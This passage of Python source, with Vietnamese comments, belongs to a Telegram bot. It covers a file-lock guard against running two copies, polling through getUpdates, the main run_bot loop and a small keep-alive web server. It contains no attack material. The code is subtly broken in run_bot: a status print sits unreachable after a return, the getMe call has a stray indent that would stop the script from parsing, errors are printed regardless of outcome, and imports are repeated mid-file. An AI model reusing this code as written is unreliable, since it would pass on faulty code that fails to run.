    Telegram se chia update cho ca 2 tien trinh -> moi lenh bi tra loi 2 lan
    (mot ban bao 'Lenh khong hop le', ban kia bao 'Da bat bao tri'...).
    Ham nay dung file lock cua he dieu hanh de chan ban thu 2 lai.
    Tra ve (ok, file_handle).
    """
    try:
        import fcntl
    except Exception:
        return True, None
    try:
        import errno as _errno
    except Exception:
        _errno = None

    for path in _lock_candidates():
        try:
            f = open(path, "a+")
        except Exception:
            continue
        try:
            fcntl.flock(f.fileno(), fcntl.LOCK_EX | fcntl.LOCK_NB)
        except OSError as e:
            code = getattr(e, "errno", None)
            if code in (11, 13, 35) or (_errno is not None and code in (_errno.EAGAIN, _errno.EWOULDBLOCK, _errno.EACCES)):
                old_pid = ""
                try:
                    f.seek(0)
                    old_pid = (f.read() or "").strip()
                except Exception:
                    pass
                try:
                    f.close()
                except Exception:
                    pass
                print("")
                print("=" * 56)
                print("  BOT DANG CHAY O TIEN TRINH KHAC" + (" (PID " + old_pid + ")" if old_pid else ""))
                print("  Khong mo duoc ban thu 2: mo 2 ban cung luc se bi tra loi 2 lan.")
                print("  Hay tat tien trinh bot cu roi chay lai ban nay.")
                print("  (Termux: bam Ctrl+C o cua so bot cu, hoac chay: pkill -f pp.py)")
                print("=" * 56)
                print("")
                return False, None
            # File system khong ho tro file lock -> thu duong khac
            try:
                f.close()
            except Exception:
                pass
            continue
        except Exception:
            try:
                f.close()
            except Exception:
                pass
            continue
        try:
            f.seek(0)
            f.truncate()
            f.write(str(os.getpid()))
            f.flush()
        except Exception:
            pass
        return True, f

    # Khong duong nao lock duoc (vd: chi co /sdcard) -> khong chan, van chay
    return True, None


def _get_updates(offset):
    try:
        r = requests.get(
            TG_API + "/getUpdates",
            params={"timeout": 25, "offset": offset},
            timeout=40,
        )
        j = r.json()

        if j.get("ok") is False:
            desc = str(j.get("description", ""))
            if "409" in desc or "conflict" in desc.lower() or "terminated by other" in desc.lower():
                now = time.time()
                if now - _LAST_CONFLICT_WARN[0] > 60:
                    _LAST_CONFLICT_WARN[0] = now
                    print("[!] Bot dang chay o noi khac.", flush=True)

        return j.get("result", [])

    except Exception as e:
        print("Loi getUpdates:", type(e).__name__, flush=True)
        time.sleep(2)
        return []


def run_bot():
    if BOT_TOKEN.strip() in ("", "DAN_TOKEN_BOT_CUA_BAN_VAO_DAY"):
        print("Chua dien BOT_TOKEN! Mo file, dien token bot (lay tu @BotFather) vao BOT_TOKEN.")
        return
        print("Dang khoi dong bot...", flush=True)
    ok, _lock_handle = _acquire_single_instance()
    if not ok:
        print("Loi: Khong lay duoc khoa bot!", flush=True)
        return
    print("Da qua buoc kiem tra chay trung.", flush=True)
        me = tg("getMe")
    print("GetMe OK:", me.get("ok"), flush=True)
    print("Loi Telegram:", me.get("description", ""), flush=True)
    uname = (me.get("result") or {}).get("username", "?")
    print(f"Bot dang chay: @{uname}", flush=True)
    try:
        tg("deleteWebhook", drop_pending_updates=False)
    except Exception:
        pass
    _load_admin()
    _load_bot_state()
    if BOT_STATE["off"]:
        print("Che do bao tri: DANG BAT (dung /unbot de mo lai)")
    _register_commands()
    threading.Thread(target=_fwd_worker, daemon=True).start()
    offset = 0
    while True:
        updates = _get_updates(offset)
        for up in updates:
            offset = up.get("update_id", offset) + 1
            try:
                handle_update(up)
            except Exception:
                traceback.print_exc()
        if not updates:
            time.sleep(0.3)
            
import os
import threading
from http.server import HTTPServer, BaseHTTPRequestHandler

class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"Bot is running")

def web_server():
    port = int(os.environ.get("PORT", 10000))
    HTTPServer(("0.0.0.0", port), Handler).serve_forever()

threading.Thread(target=web_server, daemon=True).start()

if __name__ == "__main__":
    try:
        run_bot()
    except Exception:
        traceback.print_exc()
